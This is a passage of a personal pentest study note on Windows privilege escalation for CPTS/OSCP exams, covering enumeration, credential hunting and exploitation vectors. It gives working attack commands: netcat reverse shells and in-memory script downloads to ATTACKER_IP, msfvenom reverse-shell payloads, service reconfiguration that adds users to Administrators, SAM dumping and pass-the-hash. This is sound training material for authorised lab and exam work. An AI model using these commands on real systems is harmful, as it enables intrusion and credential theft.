# 06b — Privilege Escalation (Windows)

Related: [[impacket]]

> **Contents** [[#Quick First Pass — run this immediately|Quick first pass]] · [[#Phase 1 — Enumeration|Phase 1 Enumeration]] ([[#Automated Tools|Tools]] · [[#Users & Privileges|Users & privs]] · [[#Operating System, Software & Services|OS & services]] · [[#Network|Network]] · [[#Filesystem & Credentials|Creds]] · [[#Search file contents by keyword|Keyword search]] · [[#Where else credentials hide (domain)|Domain creds]]) · [[#Turning a Finding Into an Exploit — Decision Process|Decision process]] · [[#LOLBAS & accesschk — Reference Toolkit|LOLBAS & accesschk]] · [[#Phase 2 — Exploitation Vectors|Phase 2 Exploitation]] ([[#Token Impersonation (Potato Attacks)|Potatoes]] · [[#SeBackup / SeRestore / SeTakeOwnership|SeBackup etc.]] · [[#Unquoted Service Paths|Unquoted paths]] · [[#Weak Service Permissions|Weak service perms]] · [[#Writable Service Binary|Writable binary]] · [[#AlwaysInstallElevated|AlwaysInstallElevated]] · [[#Saved Credentials|Saved creds]] · [[#Registry AutoLogon Credentials|AutoLogon]] · [[#Scheduled Task Abuse|Sched. tasks]] · [[#DLL Hijacking|DLL hijack]] · [[#Credential Dumping (once you're Admin/SYSTEM)|Cred dumping]] · [[#Pass the Hash|PtH]]) · [[#Public / Kernel Exploits — LAST RESORT|Kernel exploits]] · [[#Exam Tips (CPTS / OSCP)|Exam Tips]]

Privilege escalation on Windows means moving from a low-privilege user to **SYSTEM** or **Administrator**. The approach mirrors Linux: **enumerate first, exploit second**. One line of `whoami /priv` output often decides the whole box.

Two things to internalise before you start:

- **SYSTEM is the goal, not Administrator.** SYSTEM is the highest local account. Most Windows chains (Potato attacks, service abuse, `AlwaysInstallElevated`) land on SYSTEM directly.
- **Credential reuse is king.** Windows leaks passwords everywhere — registry, unattend files, PowerShell history, saved credentials. A found password is often faster than any exploit. Test it everywhere (`runas`, RDP, WinRM, SMB, pass-the-hash).

> **Before you start**
> 
> - **Linux target?** → [[linux]]
> - **Domain-joined box?** Local privesc is often only step one → [[0.0 index]]
> - **Meterpreter session?** `getsystem` / `local_exploit_suggester` → [[metasploit_post]]. ⚠️ **OSCP: Metasploit is one-machine-only** — every vector below has a manual route.

> **📚 Checklists to keep open**
> 
> - HackTricks — [Windows privesc checklist](https://book.hacktricks.wiki/en/windows-hardening/checklist-windows-privilege-escalation.html)
> - InternalAllTheThings — [Windows privesc](https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/windows-privilege-escalation/) (moved here from PayloadsAllTheThings)
> - LOLBAS — [lolbas-project.github.io](https://lolbas-project.github.io/) (the Windows GTFOBins — see below)
> - Priv2Admin — [github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin) (what each token privilege lets you do)

> **Reading the code blocks in this note**
> 
> - Blocks marked `TARGET MACHINE` run in **cmd.exe** unless they say PowerShell. The `# …` comments are for you to read — **cmd.exe does not treat `#` as a comment**, so don't paste them.
> - `2>nul` hides "Access is denied" noise in cmd (the Windows `2>/dev/null`). In PowerShell use `2>$null`.
> - **`C:\Temp` may not exist.** Create it (`mkdir C:\Temp`) or use a dir any user can write: `C:\Windows\Temp`, `C:\Users\Public`, or your own `%TEMP%`.
> - **`wmic` is deprecated** and missing on recent builds (Windows 11 24H2 / Server 2025). Each `wmic` command below has a PowerShell alternative.

---

## Quick First Pass — run this immediately

`whoami /all` alone often ends the box (an enabled `SeImpersonatePrivilege`, or membership in a privileged group). These are fast, quiet, and decide which vector you chase.

```powershell
# ── TARGET MACHINE (cmd) ──────────────────────────────────────

# Privileges + groups: SeImpersonate → Potato · SeBackup → SAM dump · Administrators + Medium = UAC
whoami /all

# Saved credentials → runas /savecred
cmdkey /list

# AlwaysInstallElevated: BOTH must be 0x1 → malicious MSI runs as SYSTEM
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul

# AutoLogon: DefaultPassword in plaintext
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul | findstr /i "DefaultUserName DefaultPassword AutoAdminLogon"

# PowerShell history (yours): passwords typed into commands
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt 2>nul
# PowerShell history of ALL users (readable ones)
dir /s /b C:\Users\*ConsoleHost_history.txt 2>nul

# Unattended-install files: often hold the local admin password (base64)
dir /s /b C:\Windows\Panther\Unattend.xml C:\Windows\Panther\Unattend\Unattend.xml C:\Windows\System32\sysprep\*.xml 2>nul

# Passwords in web/app configs (DB creds → reuse)
findstr /si /m "password" C:\inetpub\*.config C:\inetpub\*.xml C:\xampp\*.php 2>nul

# Non-default folders in C:\ (custom apps, scripts, backups)
dir C:\

# Scheduled tasks: SYSTEM task + writable "Task To Run" → replace the script
schtasks /query /fo LIST /v | findstr /i "TaskName Run.As.User Task.To.Run"

# Services listening only on 127.0.0.1 → tunnel to them
netstat -ano | findstr LISTENING

# OS build + patches → copy back, run WES-NG (last resort: kernel exploits)
systeminfo > C:\Windows\Temp\systeminfo.txt
```

|Command|What you're looking for|
|---|---|
|`whoami /all`|`SeImpersonate` → Potato → SYSTEM. In Administrators / Backup Operators / Server Operators → fast path|
|`cmdkey /list`|Saved creds → `runas /savecred`|
|`AlwaysInstallElevated` ×2|**Both** = `0x1` → MSI runs as SYSTEM|
|`Winlogon`|`DefaultPassword` = plaintext AutoLogon creds|
|PSReadLine history|Passwords typed into PowerShell|
|`schtasks`|SYSTEM tasks running a script you can write|
|`systeminfo`|Feed to WES-NG on your box for missing patches|

Then transfer and start **winPEAS** and work the manual categories below while it runs — **don't wait for it**. Services need `accesschk`, which also has to be transferred (see the reference section). Full winPEAS usage → [[peas]]; transfer methods → [[file_transfers]].

---

## Phase 1 — Enumeration

### Automated Tools

Automated tools give broad coverage fast but **aren't exhaustive**. The right one depends on what you can execute: a compiled `.exe`, a PowerShell script (may be blocked by ExecutionPolicy/AMSI), or a `.NET` assembly.

|Tool|Best for|Needs|
|---|---|---|
|**winPEAS**|Most comprehensive — privileges, services, creds, patches|`.exe` (or `.bat` if binaries are blocked)|
|**PrivescCheck.ps1**|Maintained PowerShell checker, clean output|PowerShell|
|**PowerUp.ps1**|Service misconfigs (also has abuse functions)|PowerShell|
|**SharpUp**|PowerUp's checks as a compiled binary|`.NET` `.exe`|
|**Seatbelt**|Deep host triage / situational awareness|`.NET` `.exe`|
|**WES-NG**|Missing-patch → CVE matching from `systeminfo`|Python **on attacker** — nothing runs on target|

> **Which to use:** start with **winPEAS**. If binaries are blocked but PowerShell works → **PrivescCheck** / **PowerUp**. If PowerShell is locked down → **SharpUp** / **Seatbelt**. For kernel CVEs → **WES-NG** on your box.

#### winPEAS

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
C:\Windows\Temp\winpeas.exe                 # full run
C:\Windows\Temp\winpeas.exe servicesinfo    # one section only
```

Colour legend, saving output, and the `.bat` fallback → [[peas]].

#### PrivescCheck

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
Set-ExecutionPolicy Bypass -Scope Process -Force   # this session only — not a machine change
. .\PrivescCheck.ps1
Invoke-PrivescCheck                                # -Extended for more checks
```

#### PowerUp / SharpUp

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"
# In-memory (nothing on disk):
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:8000/PowerUp.ps1'); Invoke-AllChecks"

# ── TARGET MACHINE — compiled alternative when PowerShell is blocked
C:\Windows\Temp\SharpUp.exe audit
```

> ⚠️ **OSCP: use PowerUp to _find_, not to _exploit_.** `Invoke-ServiceAbuse` / `Write-ServiceBinary` are automated exploitation — do the equivalent `sc config` steps by hand (shown below). That's also what your report needs to show.

#### Seatbelt

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
C:\Windows\Temp\Seatbelt.exe -group=user
C:\Windows\Temp\Seatbelt.exe TokenPrivileges CredEnum WindowsVault
```

A good second pass after winPEAS — surfaces stored credentials, vaults and token details in more depth.

#### WES-NG — Missing Patches (offline)

```bash
# ── ATTACKER MACHINE — after copying systeminfo.txt back ──────
pip install wesng
wes.py --update
wes.py systeminfo.txt -i "Elevation of Privilege" --exploits-only
```

> **The safest patch analysis** — nothing runs on the target. You just need the `systeminfo` output.

---

### Manual Enumeration

Automated tools give coverage; these checks give you the specifics. Users & privileges is the category that most often decides the box.

#### Users & Privileges

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
whoami /all          # privileges + groups (THE command)
whoami /priv
whoami /groups

net user
net user <username>                 # group membership + last logon
net localgroup administrators

# Domain-joined?
systeminfo | findstr /i "domain"
net user /domain

set                                 # environment variables — creds, odd PATH entries
```

Privileges to look for in `whoami /priv`:

|Privilege|Leads to|
|---|---|
|`SeImpersonatePrivilege`|Potato attacks → SYSTEM|
|`SeAssignPrimaryTokenPrivilege`|Potato attacks|
|`SeBackupPrivilege`|Read any file → dump SAM/SYSTEM|
|`SeRestorePrivilege`|Write any file|
|`SeTakeOwnershipPrivilege`|Own and replace any file|
|`SeDebugPrivilege`|Inject into / dump SYSTEM processes (LSASS)|
|`SeLoadDriverPrivilege`|Load a vulnerable driver (advanced)|

> **`whoami /priv` is the Windows `sudo -l` + `id`.** `SeImpersonate` is present on almost every service account (IIS `iis apppool\*`, MSSQL, `LOCAL SERVICE`, `NETWORK SERVICE`). A privilege shown as **Disabled** is still abusable — it's present in the token and can be enabled by the exploit; only a privilege that's **missing** from the list is unavailable.

#### Operating System, Software & Services

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"

# Hotfixes — gaps = missing patches
wmic qfe get Caption,HotFixID,InstalledOn
#   PowerShell:  Get-HotFix

# Installed software — vulnerable third-party apps running as SYSTEM
dir "C:\Program Files" "C:\Program Files (x86)"
#   PowerShell:  Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | select DisplayName,DisplayVersion

# Processes with their user context
tasklist /v

# Scheduled tasks — the Windows cron
schtasks /query /fo LIST /v

# Services
sc query state= all
#   PowerShell:  Get-CimInstance Win32_Service | select Name,StartName,PathName,StartMode
```

> **`systeminfo` feeds two things:** the build/architecture (to pick the right Potato or exploit) and the hotfix list (for WES-NG). Grab it early.

#### Network

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
ipconfig /all                       # multiple adapters = pivot opportunity
route print
netstat -ano | findstr LISTENING    # -o shows the PID
tasklist /fi "PID eq <PID>"         # map a PID back to a process
type C:\Windows\System32\drivers\etc\hosts
arp -a
```

> **Services bound to 127.0.0.1** are reachable only from inside — default creds and unauth access are common. Port-forward to reach them → [[pivoting]].

#### Filesystem & Credentials

Windows hides credentials in many more places than Linux. Unattend files, PowerShell history and the registry are the three highest-yield. (Full cross-OS hunting list → [[credentials]].)

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
# Unattended install files — frequently PLAINTEXT (or base64) credentials
type C:\Windows\Panther\Unattend.xml 2>nul
type C:\Windows\Panther\Unattend\Unattend.xml 2>nul
type C:\Windows\System32\sysprep\sysprep.xml 2>nul

# PowerShell history — the Windows ~/.bash_history
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt 2>nul
dir /s /b C:\Users\*ConsoleHost_history.txt 2>nul        # every user's (if readable)

# Registry — any value containing "password"
reg query HKLM /f password /t REG_SZ /s 2>nul
reg query HKCU /f password /t REG_SZ /s 2>nul

# Saved credentials
cmdkey /list

# Web configs — DB connection strings in cleartext
type C:\inetpub\wwwroot\web.config 2>nul | findstr /i "connectionString password"

# Interesting files by name
dir /s /b C:\Users\*pass* C:\Users\*cred* C:\Users\*.kdbx 2>nul

# Software that "remembers" passwords — PuTTY proxy creds
reg query HKCU\Software\SimonTatham\PuTTY\Sessions\ /f "Proxy" /s 2>nul

# AutoLogon — plaintext
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul

# SAM/SYSTEM backups left readable → offline hash dump
dir C:\Windows\Repair\ C:\Windows\System32\config\RegBack\ 2>nul
```

> **`dir /s` over all of `C:\` is slow and noisy** — start with `C:\Users`, `C:\inetpub`, and app folders, and widen only if needed.

#### Search file contents by keyword

**Think like the user first:** an IT admin's box holds scripts, RDP/WinSCP/PuTTY sessions, KeePass and "passwords.xlsx"; a dev box holds `web.config`, `.env`, Git repos; a server holds service configs. Search where that person works.

Keywords to search for (file names **and** contents):

|Group|Terms|
|---|---|
|Passwords|`password` · `passwords` · `passwd` · `pwd` · `pass` · `passphrase` · `passphrases` · `passkey` · `passkeys`|
|Accounts|`username` · `user` · `users` · `user account` · `login` · `creds` · `credential` · `credentials`|
|Keys / secrets|`key` · `keys` · `secret` · `token`|
|Apps / databases|`configuration` · `config` · `dbcredential` · `dbpassword` · `connectionString`|

```cmd
:: ── TARGET MACHINE (cmd) ──────────────────────────────────────
:: from a folder like C:\Users: /S recurse · /I ignore case · /M print file names only
cd C:\Users
findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml *.ps1 *.bat *.yml *.json
:: show the matching LINES instead (drop /M), one file type at a time
findstr /SI /C:"password" *.config
```

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
# several keywords at once, file names only
Get-ChildItem C:\Users -Recurse -Include *.txt,*.ini,*.config,*.xml,*.ps1,*.yml,*.json -ErrorAction SilentlyContinue |
  Select-String -Pattern "password|passwd|pwd|cred|secret" -List | Select-Object Path
```

> **GUI / RDP: Windows Search.** Type each term from the table into the search bar on the taskbar (or in File Explorer's search box, inside `C:\Users`), one at a time. It searches settings, file names and indexed file contents. Open every document, note and spreadsheet it finds. It only covers **indexed** folders (mostly the user's profile), so still run `findstr` / `Select-String` above for the rest of the disk.
> 
> File Explorer search box tricks (open `C:\` or `C:\Users` first, then type):
> 
> |Type|Finds|
> |---|---|
> |`password`|Files whose **name or indexed content** contains it|
> |`name:pass`|Only file **names** containing "pass"|
> |`content:password`|Only file **contents** containing "password"|
> |`*.kdbx` · `*.config` · `*.xlsx`|Files by extension (KeePass, configs, spreadsheets)|
> |`unattend` · `web.config`|Specific known files|

#### Where else credentials hide (domain)

|Place|How to check|
|---|---|
|**GPP passwords in SYSVOL** (old Group Policy `cpassword`)|Kali: `nxc smb <dc-ip> -u <user> -p '<pass>' -M gpp_password` · Windows: `findstr /S /I cpassword \\<domain>\SYSVOL\<domain>\Policies\*.xml` → decrypt with `gpp-decrypt <cpassword>`|
|**Scripts in SYSVOL / NETLOGON** (logon scripts)|`dir /s \\<domain>\SYSVOL\<domain>\scripts` · `findstr /SI password \\<domain>\NETLOGON\*`|
|**IT / dev shares** (scripts, `web.config`, backups)|`nxc smb <subnet>/24 -u <user> -p '<pass>' --shares` → `-M spider_plus` → [[netexec]] §4 · full workflow (MANSPIDER, Snaffler) → [[credentials]] §1 _Network shares_|
|**AD user/computer descriptions**|`nxc smb <dc-ip> -u <user> -p '<pass>' --users` (Description column)|
|**unattend.xml / sysprep.xml**|Block above|
|**KeePass databases** (`*.kdbx`)|`dir /s /b C:\Users\*.kdbx` → crack the master password → [[john]] (`keepass2john`)|
|**`pass.txt`, `passwords.docx/.xlsx`** on desktops, shares, SharePoint|`dir /s /b C:\Users\*pass*` (block above), spider the shares|
|**Packet captures** (`*.pcap`, `*.pcapng`, `*.cap`)|`Get-ChildItem C:\ -Recurse -Include *.pcap,*.pcapng,*.cap -ErrorAction SilentlyContinue` → copy to Kali → Pcredz / Wireshark → [[credentials]] §1 _Network traffic_|
|**Saved browser / app passwords** (Chrome, Edge, WinSCP, RDP)|Need DPAPI decryption ([[lazagne]], DPAPI tools) → [[0.7 cred_harvesting]] §4|

> Every hit goes into your creds table and gets tried everywhere → [[credentials]] §2.

---

### Turning a Finding Into an Exploit — Decision Process

For each notable finding, ask these in order. A "yes" path is your vector — go to the matching Phase 2 section.

**1. Token privileges (`whoami /priv`)**

```
SeImpersonate / SeAssignPrimaryToken  → Potato → SYSTEM. DONE.
SeBackup / SeRestore                  → dump SAM+SYSTEM → crack or pass-the-hash.
SeTakeOwnership                       → own a SYSTEM-run binary → replace it.
SeDebug                               → dump LSASS / inject into a SYSTEM process.
```

**2. Group memberships (`whoami /groups`)**

```
Administrators    → already admin — if the token is "Medium Mandatory Level", bypass UAC for full integrity.
Backup Operators  → grants SeBackup → dump SAM → crack/PtH.
Server Operators  → can reconfigure services → point one at your payload → SYSTEM.
```

**3. Services (winPEAS "Services" / PrivescCheck / accesschk)**

```
Unquoted path with spaces + a writable earlier directory + you can restart it?  → SYSTEM.
SERVICE_CHANGE_CONFIG on a service + you can restart it?                        → SYSTEM.
Writable service binary + you can restart it?                                   → SYSTEM.
```

**4. AlwaysInstallElevated** — **both** HKCU and HKLM = 1 → malicious MSI → SYSTEM. One key = nothing.

**5. Stored / found credentials**

```
cmdkey /list entry          → runas /savecred.
Password anywhere           → runas, RDP, WinRM, SMB, PtH — and spray the subnet.
```

**6. Scheduled tasks** — SYSTEM task running a file you can write → replace/append → wait → SYSTEM.

**7. Missing patches** — LPE CVE matching build + arch → run it **last**.

### The Core Question for Any Finding

> **"Does this let me run a command, read a file, or write a file as SYSTEM or Administrator — and can I actually satisfy its requirements?"**

- Unquoted path where **no directory is writable** → **not a vector**
- Weak service config but you **can't restart** it and no reboot is coming → **not a vector**
- `SeImpersonate` but the Potato is **caught by AV** → try another Potato build or another vector
- CVE needing a **build/arch you don't have** → **move on**

---

## LOLBAS & accesschk — Reference Toolkit

Windows has no "SUID → shell" table because it escalates through **tokens and services**, not setuid binaries. Two references fill that gap.

### LOLBAS — the Windows GTFOBins

[lolbas-project.github.io](https://lolbas-project.github.io/) — **Living Off The Land Binaries And Scripts**: signed Microsoft binaries you can abuse to **download**, **execute**, or **bypass application whitelisting** (AppLocker/WDAC). Same workflow as GTFOBins: search the binary → pick the function you need (Download, Execute, AWL Bypass, …) → copy the command.

It rarely hands you SYSTEM by itself — it's how you get tools **onto** a locked-down box and **run** them.

|Binary|Typical use|
|---|---|
|`certutil`|Download files (often flagged by Defender now)|
|`bitsadmin`|Download via BITS|
|`regsvr32`|Run a remote `.sct` scriptlet (AppLocker bypass)|
|`mshta`|Run remote HTA / JScript|
|`rundll32`|Run DLL exports and JScript|
|`msbuild`|Compile + run inline C# (AppLocker bypass)|
|`InstallUtil`|Run code via a `.NET` installer class|

### accesschk — Service ACL Checker (Sysinternals)

Answers "which services can my user reconfigure?" — the question behind the two most common service vectors. It's not built in; transfer `accesschk64.exe` from the Sysinternals suite.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
accesschk64.exe /accepteula -uwcqv "Authenticated Users" *
accesschk64.exe /accepteula -uwcqv "Users" *
accesschk64.exe /accepteula -uwcqv %USERNAME% *
accesschk64.exe /accepteula -ucqv <servicename>       # full ACL of one service
accesschk64.exe /accepteula -uwdq "C:\Program Files\Some Folder"   # directory write access
```

Flags: `-u` suppress errors · `-w` show only write access · `-c` target is a service · `-d` target is a directory · `-q` no banner · `-v` verbose (show the specific rights).

`SERVICE_CHANGE_CONFIG` or `SERVICE_ALL_ACCESS` in the output = exploitable. Without accesschk, `sc sdshow <service>` prints the raw SDDL, and PrivescCheck reports the same thing in plain English.

---

## Phase 2 — Exploitation Vectors

> **Payloads for service vectors use `msfvenom -f exe-service`.** msfvenom and `multi/handler` aren't counted as "using Metasploit" on OSCP the way exploit modules and Meterpreter are — but check the current exam guide. A plain netcat listener works for every `shell_reverse_tcp` payload. Payload syntax → [[metasploit_msfvenom]]; listeners → [[shells]].

### Token Impersonation (Potato Attacks)

When your account holds **`SeImpersonatePrivilege`** or **`SeAssignPrimaryTokenPrivilege`**, you can trick a SYSTEM process into authenticating to you, capture its token, and run a process with it.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
whoami /priv | findstr /i "Impersonate AssignPrimaryToken"

PrintSpoofer64.exe -i -c cmd                       # interactive SYSTEM cmd (needs an interactive shell)
PrintSpoofer64.exe -c "C:\Windows\Temp\nc.exe ATTACKER_IP 4444 -e cmd"   # reverse shell as SYSTEM

GodPotato-NET4.exe -cmd "cmd /c whoami"
GodPotato-NET4.exe -cmd "C:\Windows\Temp\nc.exe ATTACKER_IP 4444 -e cmd"

JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c C:\Windows\Temp\rev.bat" -t * -c {CLSID}
```

|Potato|Works on|Requires|
|---|---|---|
|**PrintSpoofer**|Win10 / Server 2016–2019|`SeImpersonate`; Print Spooler running|
|**GodPotato**|Win8–11 / Server 2012–2022|`SeImpersonate`; matching .NET build (`-NET4` / `-NET35`)|
|**JuicyPotato**|≤ Server 2016 / Win10 1803|`SeImpersonate` or `SeAssignPrimaryToken`; a valid **CLSID** for that OS|
|**RoguePotato**|Win10 / Server 2019|`SeImpersonate`; a redirector you control on port 135|
|**RogueWinRM**|Win10 / Server 2019|`SeImpersonate`; **port 5985 not in use**|
|**SweetPotato**|Broad (bundles techniques)|`SeImpersonate`|

```powershell
# ── TARGET MACHINE — RogueWinRM (good from an IIS web-shell foothold) ──
RogueWinRM.exe -p "C:\Windows\Temp\nc64.exe" -a "-e cmd.exe ATTACKER_IP 4444"
# BITS auto-connects to 5985 as SYSTEM; if WinRM isn't using it, the fake listener catches that auth.
```

> **Picking one:** modern (2019/2022, Win10/11) → **PrintSpoofer** or **GodPotato**. Spooler disabled → **GodPotato**. Old (≤2016) → **JuicyPotato** with the right CLSID. Web shell with 5985 free → **RogueWinRM**. Use **non-interactive** forms (`-c "<command>"`) from a web shell — `-i` needs a real interactive shell.

> **[FIELD NOTE] `getsystem` and suddenly-bigger privileges.** In Meterpreter, `getsystem` (at the `meterpreter >` prompt — not inside `shell`) automates these impersonation tricks. When it works, every process you spawn afterwards inherits the SYSTEM token, so a later `whoami /priv` shows the full ~30-privilege set. `whoami` → `nt authority\system` is the definitive check — service accounts can also carry big privilege sets by design. ⚠️ OSCP: counts as your one Metasploit machine.

### SeBackup / SeRestore / SeTakeOwnership

**`SeBackupPrivilege` / `SeRestorePrivilege`** — read/write any file, ignoring its ACL. Common via **Backup Operators**. Use it to save the SAM and SYSTEM hives and extract local hashes offline.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
reg save hklm\sam    C:\Windows\Temp\sam.hive
reg save hklm\system C:\Windows\Temp\system.hive
# Copy both back to your box (SMB share / evil-winrm download) → [[file_transfers]]
```

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
secretsdump.py -sam sam.hive -system system.hive LOCAL
#   Administrator:500:aad3b...:<NT hash>:::
psexec.py -hashes :<NT_hash> administrator@<target>      # SYSTEM shell, no cracking
```

> If the privilege is listed but `reg save` says access denied, you may be in a **UAC-filtered** (medium-integrity) session — you need a high-integrity process (e.g. log in over WinRM, which isn't UAC-filtered). On a **domain controller**, SeBackup leads to `ntds.dit` instead → [[0.7 cred_harvesting]].

**`SeTakeOwnershipPrivilege`** — take ownership of any object, grant yourself full control, and replace it. Classic target: an accessibility binary that runs as SYSTEM on the lock screen.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
takeown /f C:\Windows\System32\Utilman.exe
icacls C:\Windows\System32\Utilman.exe /grant %USERNAME%:F
copy /y C:\Windows\System32\cmd.exe C:\Windows\System32\Utilman.exe
# Lock screen (or RDP login screen) → Ease of Access icon → cmd.exe as SYSTEM.
# sethc.exe works the same way (Shift ×5).
```

> Needs a console/RDP session to reach the lock screen — not useful from a reverse shell alone.

### Unquoted Service Paths

When a service path contains **spaces and no quotes**, Windows doesn't know where the executable name ends. It tries each space-separated fragment in turn, appending `.exe`. If you can write an executable at an earlier fragment, Windows runs **yours** with the service's privileges.

```
Path:  C:\Program Files\Some Service\service.exe
Windows tries, in order:
  C:\Program.exe
  C:\Program Files\Some.exe          ← writable dir here? you win
  C:\Program Files\Some Service\service.exe
```

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
# 1. Find unquoted auto-start paths outside C:\Windows
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
#   PowerShell:
#   Get-CimInstance Win32_Service | ? { $_.PathName -notmatch '^"' -and $_.PathName -match ' .*\.exe' } | select Name,PathName,StartName

# 2. Can you write to an earlier directory?
icacls "C:\Program Files\Some Service"
#   (F) full, (M) modify, (W) write for your user/group = writable

# 3. Who does it run as, and can you restart it?
sc qc <servicename>                   # SERVICE_START_NAME : LocalSystem = the prize
sc stop <servicename>                 # access denied? then you need a reboot (shutdown /r /t 0 if allowed)
```

```bash
# ── ATTACKER MACHINE — payload named after the fragment ───────
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe-service -o Some.exe
```

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
copy C:\Windows\Temp\Some.exe "C:\Program Files\Some.exe"
sc stop <servicename>
sc start <servicename>                # nc -lvnp 4444 on attacker first
```

> **Use `-f exe-service`, not `-f exe`.** The Service Control Manager expects the binary to report back; a plain `exe` gets killed (error 1053), so your shell may die instantly. This applies to every service vector below.

### Weak Service Permissions

A correctly quoted service is still exploitable if your user can **reconfigure it** (`SERVICE_CHANGE_CONFIG`).

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
accesschk64.exe /accepteula -uwcqv %USERNAME% *
sc qc <servicename>

# Repoint the binary — and make sure it runs as LocalSystem
sc config <servicename> binPath= "C:\Windows\Temp\rev-svc.exe" obj= LocalSystem
#   the space AFTER each "=" is required by sc.exe

# …or skip the payload and run a single command:
sc config <servicename> binPath= "cmd /c net localgroup administrators <user> /add"

sc stop <servicename>
sc start <servicename>                # a cmd one-liner "fails to start" — but it already ran
net localgroup administrators         # confirm
```

> **You also need restart rights** (`SERVICE_START`/`SERVICE_STOP`) or a reboot. `accesschk -ucqv <service>` shows both.
> 
> **Note:** after adding yourself to Administrators, your current shell's token doesn't change — open a new logon (RDP/WinRM/psexec with your creds) to use the new group.

> **`sc` vs `sc.exe` in PowerShell** — in PowerShell `sc` is an alias for `Set-Content`. Always type **`sc.exe`** there.

### Writable Service Binary

If the service `.exe` itself is writable, overwrite it.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
sc qc <servicename>                                    # note BINARY_PATH_NAME
icacls "C:\Path\To\service.exe"                        # (F)/(M)/(W) for you = writable
move "C:\Path\To\service.exe" "C:\Path\To\service.exe.bak"    # keep a backup — restore it after
copy /y C:\Windows\Temp\payload.exe "C:\Path\To\service.exe"   # built with -f exe-service
sc stop <servicename> & sc start <servicename>
```

### AlwaysInstallElevated

If **both** HKCU and HKLM `AlwaysInstallElevated` are `1`, any MSI installs as **SYSTEM** — even launched by a low-privilege user.

```powershell
# ── TARGET MACHINE — verify BOTH are 0x1 ──────────────────────
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f msi -o evil.msi
nc -lvnp 4444
```

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
msiexec /quiet /qn /i C:\Windows\Temp\evil.msi
```

### Saved Credentials

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
cmdkey /list
runas /savecred /user:<DOMAIN\>Administrator "C:\Windows\Temp\nc.exe ATTACKER_IP 4444 -e cmd"
```

> `runas` opens a **new process** — from a reverse shell you won't see its output, so launch a reverse shell (or write output to a file) rather than an interactive `cmd`.

> Look for `Target: Domain:interactive=<HOST or DOMAIN>\<user>` in the `cmdkey` output: that's a saved logon you can reuse with `runas /savecred`. `WindowsLive:…virtualapp/didlogical` entries are noise. Reading every entry type + dumping the plaintext → [[0.7 cred_harvesting]] (Credential Manager).

### Registry AutoLogon Credentials

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
# DefaultUserName + DefaultPassword = plaintext → reuse via RDP / evil-winrm / runas
```

### Scheduled Task Abuse

As with Linux cron, there are two angles: **create a task**, or **hijack one that already runs as SYSTEM**.

- **Creating** a task as a low-priv user only runs it **as you** — creating a SYSTEM task needs admin. So for privesc, hijacking is the realistic path.
- **Hijacking:** a SYSTEM task that runs a script/binary **you can write**.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
schtasks /query /fo LIST /v | findstr /i "TaskName Run.As.User Task.To.Run Next.Run.Time"
#   PowerShell:  Get-ScheduledTask | ? {$_.Principal.UserId -match 'SYSTEM'} | select TaskName,@{n='Run';e={$_.Actions.Execute}}

icacls "C:\Path\To\task_script.bat"           # writable?
echo C:\Windows\Temp\nc.exe ATTACKER_IP 4444 -e cmd >> "C:\Path\To\task_script.bat"
```

> Check **Next Run Time** — if it fires daily or on reboot, it isn't practical in a time-boxed lab.

### DLL Hijacking

A SYSTEM process loading a DLL by name from a directory you can write → drop a malicious DLL with that name. winPEAS/PrivescCheck flag candidates (including writable directories in the system `PATH`). You still need a way to trigger the load (service restart / reboot). Higher effort — pursue it when simpler vectors don't apply.

### Credential Dumping (once you're Admin/SYSTEM)

**Admin now? Loot the box before moving on:** SAM/SYSTEM/SECURITY (local hashes, DCC2, service passwords), LSASS (logged-in users), DPAPI (saved passwords) → full steps in [[0.7 cred_harvesting]].

```bash
# ── ATTACKER MACHINE — fastest route, nothing on the target's disk ──
